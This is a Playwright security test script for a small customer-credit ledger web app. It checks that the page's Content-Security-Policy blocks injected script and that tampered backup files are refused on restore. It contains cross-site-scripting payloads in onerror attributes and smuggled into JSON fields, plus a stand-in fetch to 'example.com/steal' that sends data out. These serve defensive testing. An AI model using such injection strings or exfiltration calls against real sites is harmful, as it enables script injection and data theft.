// Security checks: the page's Content-Security-Policy works, and a booby-trapped backup file
// (sent over Telegram, say) can't run script or be restored.
// Usage: node tests/security.js http://localhost:8765/
const { chromium, devices } = require('playwright');
const fs = require('fs'), os = require('os'), path = require('path');
const BASE = process.argv[2] || 'http://localhost:8765/';
let fails = 0;
const ok = (name, cond, extra = '') => { if (!cond) fails++; console.log(`${cond ? 'PASS' : 'FAIL'}  ${name} ${extra}`); };

(async () => {
  const b = await chromium.launch();
  const ctx = await b.newContext({ ...devices['Pixel 7'] });
  const p = await ctx.newPage();
  const errs = [];
  p.on('pageerror', (e) => errs.push(e.message));
  p.on('console', (m) => { if (m.type() === 'error') errs.push(m.text()); });
  await p.goto(BASE);
  await p.locator('[data-action=add-customer]').waitFor();

  const csp = await p.evaluate(() => document.querySelector('meta[http-equiv="Content-Security-Policy"]')?.content || '');
  ok('page has a Content-Security-Policy', /script-src 'self' 'sha256-[A-Za-z0-9+/=]+'/.test(csp), csp.slice(0, 80));
  ok('the app\'s own script runs under it (no CSP errors)', !errs.some((e) => /Content Security Policy/i.test(e)), errs.join(' | '));

  // Script slipped into the page as HTML must not run.
  await p.evaluate(() => {
    const d = document.createElement('div');
    d.innerHTML = '<img src="x-missing.png" onerror="window.__pwned = 1">';
    document.body.appendChild(d);
    const s = document.createElement('script'); s.textContent = 'window.__pwned2 = 1'; document.body.appendChild(s);
  });
  await p.waitForTimeout(500);
  ok('injected onerror handler is blocked', await p.evaluate(() => window.__pwned === undefined));
  ok('injected inline <script> is blocked', await p.evaluate(() => window.__pwned2 === undefined));
  ok('sending data to another site is blocked', await p.evaluate(() => fetch('https://example.com/steal', { method: 'POST', body: 'x' }).then(() => false, () => true)));

  // A backup whose ids carry HTML: refused, nothing saved, nothing ran.
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-'));
  const evilFile = path.join(tmp, 'shemsu-backup-evil.json');
  fs.writeFileSync(evilFile, JSON.stringify({
    customers: [{ id: '"><img src=x onerror="window.__pwned3=1">', name: 'Abebe', phone: '' }],
    transactions: [{ id: 'a1', customerId: 'x', type: 'credit" onclick="1', amount: 5, note: '', date: new Date().toISOString() }],
  }));
  const restore = async (file) => {
    await p.click('[data-action=menu]');
    const [chooser] = await Promise.all([p.waitForEvent('filechooser'), p.click('[data-restore]')]);
    await chooser.setFiles(file);
  };
  const before = await p.evaluate(() => localStorage.getItem('shemsu-data-v1'));
  await restore(evilFile);
  await p.waitForTimeout(400);
  ok('booby-trapped backup is refused (no restore preview)', !(await p.locator('[data-restore-preview]').isVisible()));
  ok('ledger untouched', (await p.evaluate(() => localStorage.getItem('shemsu-data-v1'))) === before);
  ok('nothing from the file ran', await p.evaluate(() => window.__pwned3 === undefined));

  // Wrong types (amount as text, unknown entry type) are refused too.
  const badFile = path.join(tmp, 'shemsu-backup-bad.json');
  fs.writeFileSync(badFile, JSON.stringify({
    customers: [{ id: 'c1', name: 'Abebe', phone: '' }],
    transactions: [{ id: 't1', customerId: 'c1', type: 'gift', amount: '5', date: new Date().toISOString() }],
  }));
  await restore(badFile);
  await p.waitForTimeout(400);
  ok('backup with wrong field types is refused', !(await p.locator('[data-restore-preview]').isVisible()));

  // Junk dates and negative amounts are refused.
  const junkFile = path.join(tmp, 'shemsu-backup-junk.json');
  fs.writeFileSync(junkFile, JSON.stringify({
    customers: [{ id: 'c1', name: 'Abebe', phone: '' }],
    transactions: [{ id: 't1', customerId: 'c1', type: 'credit', amount: 5, date: '"><b x=1' }],
  }));
  await restore(junkFile);
  await p.waitForTimeout(400);
  ok('backup with a junk date is refused', !(await p.locator('[data-restore-preview]').isVisible()));
  const negFile = path.join(tmp, 'shemsu-backup-neg.json');
  fs.writeFileSync(negFile, JSON.stringify({
    customers: [{ id: 'c1', name: 'Abebe', phone: '' }],
    transactions: [{ id: 't1', customerId: 'c1', type: 'payment', amount: -500, date: new Date().toISOString() }],
  }));
  await restore(negFile);
  await p.waitForTimeout(400);
  ok('backup with a negative amount is refused', !(await p.locator('[data-restore-preview]').isVisible()));

  // A normal backup (old-style entries without items, an entry whose customer is gone) still restores.
  const goodFile = path.join(tmp, 'shemsu-backup-good.json');
  const now = new Date().toISOString();
  fs.writeFileSync(goodFile, JSON.stringify({
    customers: [{ id: 'mabc123xyz', name: 'ከበደ', phone: '0911000000', createdAt: now }, { id: 'mabc124', name: 'Sara' }],
    transactions: [
      { id: 't1', customerId: 'mabc123xyz', type: 'credit', amount: 120.5, note: 'ስኳር 1×120.5', date: now, items: [{ name: 'ስኳር', qty: 1, price: 120.5 }] },
      { id: 't2', customerId: 'mabc123xyz', type: 'payment', amount: 20, note: '', date: now },
      { id: 't3', customerId: 'gone1', type: 'credit', amount: 10, note: 'old', date: now },
    ],
    items: { 'ስኳር': { price: 120.5, used: now } },
  }));
  await restore(goodFile);
  await p.locator('[data-restore-preview]').waitFor({ state: 'visible' });
  await p.click('[data-confirm-restore]');
  await p.waitForTimeout(300);
  ok('normal backup still restores', (await p.locator('.customer').count()) === 2);

  // Opening one of the app's files directly (e.g. a shared link to /sw.js) must not replace the app.
  await p.evaluate(() => navigator.serviceWorker.ready);
  await p.goto(new URL('sw.js', BASE).href);
  await p.waitForTimeout(500);
  await p.goto(BASE);
  ok('app still opens after viewing /sw.js directly', await p.locator('[data-action=add-customer]').isVisible().catch(() => false));

  await b.close();
  console.log(fails ? `${fails} FAILED` : 'all passed');
  process.exit(fails ? 1 : 0);
})().catch((e) => { console.error(e); process.exit(1); });
